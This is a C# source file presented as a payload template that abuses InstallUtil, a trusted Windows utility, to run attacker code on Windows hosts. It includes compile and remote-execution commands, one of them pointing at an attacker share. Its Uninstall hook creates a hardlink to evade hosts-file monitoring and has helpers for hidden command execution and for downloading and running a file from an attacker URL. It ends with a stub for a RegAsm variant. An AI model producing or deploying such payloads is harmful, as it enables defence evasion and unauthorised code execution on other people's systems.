// payload_installutil.cs
// 
// InstallUtil-compatible payload for DCOM execution
// 
// Compile:
//   csc.exe /target:library /r:System.Configuration.Install.dll /out:payload.dll payload_installutil.cs
//
// Execute remotely:
//   InstallUtil.exe /logfile= /LogToConsole=false /U payload.dll
//   InstallUtil.exe /logfile= /LogToConsole=false /U \\attacker\share\payload.dll

using System;
using System.Runtime.InteropServices;
using System.Configuration.Install;
using System.Diagnostics;

[System.ComponentModel.RunInstaller(true)]
public class Payload : Installer
{
    // P/Invoke for CreateHardLink
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateHardLink(
        string lpFileName,
        string lpExistingFileName,
        IntPtr lpSecurityAttributes
    );

    // Called when InstallUtil /U is used (Uninstall mode)
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        try
        {
            // === PAYLOAD CODE HERE ===
            
            // Example 1: Create hardlink to bypass hosts file monitoring
            string target = @"C:\Windows\System32\drivers\etc\hosts2";
            string source = @"C:\Windows\System32\drivers\etc\hosts";
            
            bool result = CreateHardLink(target, source, IntPtr.Zero);
            
            // Example 2: Execute a command (uncomment if needed)
            // ExecuteCommand("whoami > C:\\Windows\\Temp\\output.txt");
            
            // Example 3: Download and execute (uncomment if needed)
            // DownloadAndExecute("http://attacker/payload.exe", "C:\\Windows\\Temp\\p.exe");
            
            // === END PAYLOAD CODE ===
        }
        catch
        {
            // Silent failure
        }
    }

    // Called when InstallUtil is used without /U (Install mode)
    public override void Install(System.Collections.IDictionary stateSaver)
    {
        // Can also put payload here, but Uninstall is more commonly used
        // because it doesn't require state saving
    }

    // Helper: Execute command
    private void ExecuteCommand(string command)
    {
        ProcessStartInfo psi = new ProcessStartInfo
        {
            FileName = "cmd.exe",
            Arguments = "/c " + command,
            WindowStyle = ProcessWindowStyle.Hidden,
            CreateNoWindow = true,
            UseShellExecute = false
        };
        
        Process.Start(psi);
    }

    // Helper: Download and execute
    private void DownloadAndExecute(string url, string path)
    {
        using (var client = new System.Net.WebClient())
        {
            client.DownloadFile(url, path);
        }
        
        Process.Start(path);
    }
}


// =============================================================================
// Alternative: RegAsm/RegSvcs compatible payload
// =============================================================================

/*
[ComVisible(true)]
[Guid("YOUR-GUID-HERE")]
public class RegAsmPayload : ServicedComponent
{
    [ComRegisterFunction]
    public static void Register(Type t)
    {
        // Payload code here - executes during RegAsm registration
    }

    [ComUnregisterFunction]
    public static void Unregister(Type t)
    {
        // Payload code here - executes during RegAsm unregistration
    }
}
*/
